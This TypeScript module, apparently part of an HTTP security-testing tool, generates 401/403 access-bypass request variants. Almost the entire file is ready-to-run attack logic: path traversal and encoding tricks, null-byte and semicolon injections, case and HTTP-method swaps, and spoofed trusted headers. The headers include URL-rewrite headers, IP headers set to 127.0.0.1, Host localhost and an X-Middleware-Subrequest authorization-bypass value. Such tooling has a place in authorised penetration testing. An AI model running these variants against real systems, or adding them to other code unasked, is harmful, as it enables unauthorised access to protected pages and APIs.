import type { ComposeRequest } from './model'

/** One generated 401/403 access-bypass attempt. */
export interface BypassVariant {
    label: string
    request: ComposeRequest
}

export const suffix = [
    '/',
    '//',
    '/.',
    '/..',
    '/..;/',
    '/.;/',
    '/%2e/',
    '/%2e%2e/',
    '/%2f',
    '/%252f',
    '/%20',
    '/%09',
    '/%00',
    '/%23',
    '/%3f',
    '.json',
    '.html',
    '.css',
    '.js',
    '.bak',
    '~',
    ';',
    '/;',
    '?'
]
export const prefix = [
    '//',
    '/./',
    '/../',
    '/%2e%2e/',
    '/%2f/',
    '/%252f/',
    '/..;/',
    '/;/',
    '/%09/',
    '/%00/',
    '/%20/',
    '/%23/'
]
export const middle = [
    '%2f',
    '%252f',
    '%2e',
    '%2e%2e',
    '..;/',
    '.;/',
    '%09',
    '%00',
    '%20',
    '%23',
    ';'
]
export const methods = ['GET', 'POST', 'PUT', 'PATCH', 'DELETE', 'OPTIONS', 'TRACE', 'HEAD']
const urlHeaders = [
    'X-Original-URL',
    'X-Rewrite-URL',
    'X-Override-URL',
    'X-Forwarded-URI',
    'X-Forwarded-Path',
    'X-Original-URI'
]
const ipHeaders = [
    'X-Forwarded-For',
    'X-Real-IP',
    'X-Client-IP',
    'X-Originating-IP',
    'X-Remote-IP',
    'X-Remote-Addr',
    'CF-Connecting-IP',
    'True-Client-IP'
]

export const pct = (char: string) => '%' + char.charCodeAt(0).toString(16).padStart(2, '0')

/** Same request with a new raw path, keeping its query string. */
export function withPath(request: ComposeRequest, path: string): ComposeRequest {
    const url = new URL(request.url)
    url.pathname = path
    return { ...request, url: url.toString() }
}

export function withHeader(request: ComposeRequest, name: string, value: string): ComposeRequest {
    const headers = Object.fromEntries(
        Object.entries(request.headers).filter(([key]) => key.toLowerCase() !== name.toLowerCase())
    )
    return { ...request, headers: { ...headers, [name]: value } }
}

/** Same request without the named header. */
export function withoutHeader(request: ComposeRequest, name: string): ComposeRequest {
    const headers = Object.fromEntries(
        Object.entries(request.headers).filter(([key]) => key.toLowerCase() !== name.toLowerCase())
    )
    return { ...request, headers }
}

/** Path prefix/suffix, encoding, case, method and trusted-header tricks from gobypass403. */
export function bypassVariants(request: ComposeRequest): BypassVariant[] {
    const url = new URL(request.url)
    const path = url.pathname
    const trimmed = path !== '/' ? path.replace(/\/+$/, '') : path
    const lastSlash = trimmed.lastIndexOf('/')
    const last = trimmed.slice(lastSlash + 1)
    const parent = trimmed.slice(0, lastSlash) || ''
    const variants: BypassVariant[] = []
    const add = (label: string, next: ComposeRequest) => variants.push({ label, request: next })

    add('original', request)
    for (const tail of suffix)
        add(`suffix:${tail}`, withPath(request, (trimmed === '/' ? '' : trimmed) + tail))
    for (const head of prefix)
        add(`prefix:${head}`, withPath(request, head + (trimmed === '/' ? '' : trimmed)))
    for (const filler of middle) {
        add(`mid:${filler}`, withPath(request, `${parent}/${filler}${last}`))
        add(`mid:${filler}/`, withPath(request, `${trimmed}/${filler}`))
    }
    add('case:upper', withPath(request, path.toUpperCase()))
    add('case:lower', withPath(request, path.toLowerCase()))
    add('case:last', withPath(request, trimmed.slice(0, -1) + last.slice(-1).toUpperCase()))
    if (last) {
        add(
            `encode:first:${pct(last[0])}`,
            withPath(request, `${parent}/${pct(last[0])}${last.slice(1)}`)
        )
        add(
            `encode:last:${pct(last.slice(-1))}`,
            withPath(request, `${parent}/${last.slice(0, -1)}${pct(last.slice(-1))}`)
        )
        add(
            `encode:double:${pct(last.slice(-1))}`,
            withPath(request, `${parent}/${last.slice(0, -1)}%25${pct(last.slice(-1)).slice(1)}`)
        )
    }
    for (const method of methods)
        if (method !== request.method) add(`method:${method}`, { ...request, method })
    for (const name of urlHeaders) {
        add(`header:${name}`, withHeader(request, name, `${path}${url.search}`))
        add(`root:${name}`, withHeader(withPath(request, '/'), name, `${path}${url.search}`))
    }
    for (const name of ipHeaders) add(`ip:${name}`, withHeader(request, name, '127.0.0.1'))
    for (const [name, value] of [
        ['X-Forwarded-Host', 'localhost'],
        ['X-Host', 'localhost'],
        ['Host', 'localhost'],
        ['X-Forwarded-Proto', 'https'],
        ['X-Forwarded-Scheme', 'https'],
        ['X-Forwarded-SSL', 'on'],
        ['Front-End-Https', 'on'],
        ['X-Url-Scheme', 'https'],
        ['X-Forwarded-Port', '443'],
        ['X-Port', '443'],
        ['Forwarded', 'for=127.0.0.1;proto=https;host=localhost'],
        ['X-Middleware-Subrequest', 'middleware:middleware:middleware:middleware:middleware']
    ] as const)
        add(`header:${name}`, withHeader(request, name, value))

    // Deduplicate: several tricks can produce the same request.
    const seen = new Set<string>()
    return variants.filter(({ request: r }) => {
        const key = `${r.method} ${r.url} ${JSON.stringify(r.headers)} ${r.body}`
        if (seen.has(key)) return false
        seen.add(key)
        return true
    })
}
